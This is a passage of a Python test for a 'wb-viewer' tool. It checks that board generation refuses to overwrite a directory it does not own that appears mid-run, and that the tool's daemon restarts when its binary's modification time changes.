                "open(os.path.join(stage_out, 'contact.png'), 'wb').write(b'ok')",
                f"ub = {str(unowned_board)!r}",
                "os.makedirs(ub, exist_ok=True)",
                "open(os.path.join(ub, 'midrun.txt'), 'w').write('KEEP_RACE\\n')",
            ]),
        )
        try:
            wbv_cli_mod._generate_owned_board(str(race_board_gen), str(out_png), str(unowned_board))
            raise AssertionError("expected ValueError when unowned board_out appears mid-generation")
        except ValueError:
            pass
        assert (unowned_board / "midrun.txt").read_text(encoding="utf-8") == "KEEP_RACE\n"
        shutil.rmtree(unowned_board)

        # Touch binary mtime -> wb-viewer automatically restarts stale daemon, and --board generates owned wb-art-board contact.png (and replaces owned board on second call)!
        now_ns = _tm.time_ns() + 5_000_000_000
        os.utime(fake_daemon, ns=(now_ns, now_ns))
        r_shot2 = subprocess.run([str(viewer_bin), "shot", "08", "--res", "1080p", "--board", "--out", str(out_png), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_shot2.returncode == 0, r_shot2.stdout + r_shot2.stderr
        assert (tmp_path / "shot08_board" / "contact.png").is_file()
        assert (tmp_path / "shot08_board" / ".wb-viewer-board-owned").is_file()
        r_shot3 = subprocess.run([str(viewer_bin), "shot", "08", "--res", "1080p", "--json", "--board", "--out", str(out_png), "--repo", str(prepo)], env=venv, capture_output=True, text=True)
        assert r_shot3.returncode == 0
        shot3_doc = json.loads(r_shot3.stdout)
        assert shot3_doc["path"] == str(out_png) and Path(shot3_doc["path"]).is_file()
        st2 = json.loads(subprocess.check_output([str(viewer_bin), "status", "--json", "--repo", str(prepo)], env=venv, text=True))
        assert st2["pid"] != pid1, "daemon must restart when binary mtime changes"
    finally:
        subprocess.run([str(viewer_bin), "stop", "--repo", str(prepo)], env=venv, capture_output=True)
        subprocess.run([str(viewer_bin), "stop", "--repo", str(wt2)], env=venv, capture_output=True)





